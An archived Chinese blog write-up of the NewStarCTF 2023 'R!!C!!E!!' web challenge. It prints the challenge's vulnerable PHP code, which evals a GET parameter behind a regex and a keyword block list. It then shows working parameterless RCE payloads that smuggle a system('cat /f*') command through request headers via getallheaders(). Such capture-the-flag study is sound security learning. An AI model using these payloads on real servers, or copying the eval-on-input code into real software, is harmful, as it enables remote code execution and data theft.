---
title: 【newstarctf2023】 无参数 rce
author: '214'
blog_name: 貳壹肆の博客
blog_url: https://www.214polaris.top/
source_url: https://www.214polaris.top/2023/10/14/newstarctf-%E6%97%A0%E5%8F%82%E6%95%B0-rce
published_at: '2023-10-13'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- RCE
- 无参数绕过
summary: 【newstarctf】 R!!C!!E!! 无参数 RCE打开靶机，提示我们再找信息，dirsearch一下发现有 git 泄露，url请求该 path 拿到 git 文件，放到 cyberchef 里解密看到有其他的 php
  文件，打开后看到源代码： 1234567<?php highlight_file(__FI...
license: 版权归原作者所有
content_hash: sha256:abfcc22e78f561a993201f830aeb5883b3be1202068dfb25ddc5f3acb73e95d5
---

> **原文标题**：【newstarctf2023】 无参数 rce
> **作者 / 博客**：214（[貳壹肆の博客](https://www.214polaris.top/)）
> **原文链接**：<https://www.214polaris.top/2023/10/14/newstarctf-%E6%97%A0%E5%8F%82%E6%95%B0-rce>
> **发布日期**：2023-10-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 【newstarctf】 R!!C!!E!! 无参数 RCE

打开靶机，提示我们再找信息，dirsearch一下发现有 git 泄露，url请求该 path 拿到 git 文件，放到 cyberchef 里解密看到有其他的 php 文件，打开后看到源代码：

```php
<?php
highlight_file(__FILE__);
if (';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['star'])) {
    if(!preg_match('/high|get_defined_vars|scandir|var_dump|read|file|php|curent|end/i',$_GET['star'])){
        eval($_GET['star']);
    }
}
```

很明显是一道 RCE 题，这边要绕正则，第一个正则是

```
preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['star'])
```

这是一个很经典的无参正则，他可以匹配

- func();
- func(func2());
- func(func2(func3()));
- func1(func2($_POST[a])); 这个自己发现的，没准什么时候能用上

然后就导致后面 preg＿match 不能绕过，只能选 preg＿match 过滤以外的无参数 RCE。

注意到这里没有限制getallheaders(),getallheaders()是一个无参获取所有请求头内容的函数，返回请求头数组，然后 next 也没有禁用，经检查发现他没有验证请求头完整性，我们就删掉其他参数只剩下 next 能检测到的参数就能从 header 获取 RCE 内容了。

故构造 payload 为：

```
?star=eval(next(getallheaders()));
```

请求头里将Cache-Control字段的值改为：

```
system('cat /f*');
```

即可获取 flag

![](./images/01.webp)

官方题解构造的 payload 是：

```
?star=eval(pos(array_reverse(getallheaders())));
```

她们的思路是反转 header 数组再定位当前元素获取命令，命令放在请求头数组最后的元素上。
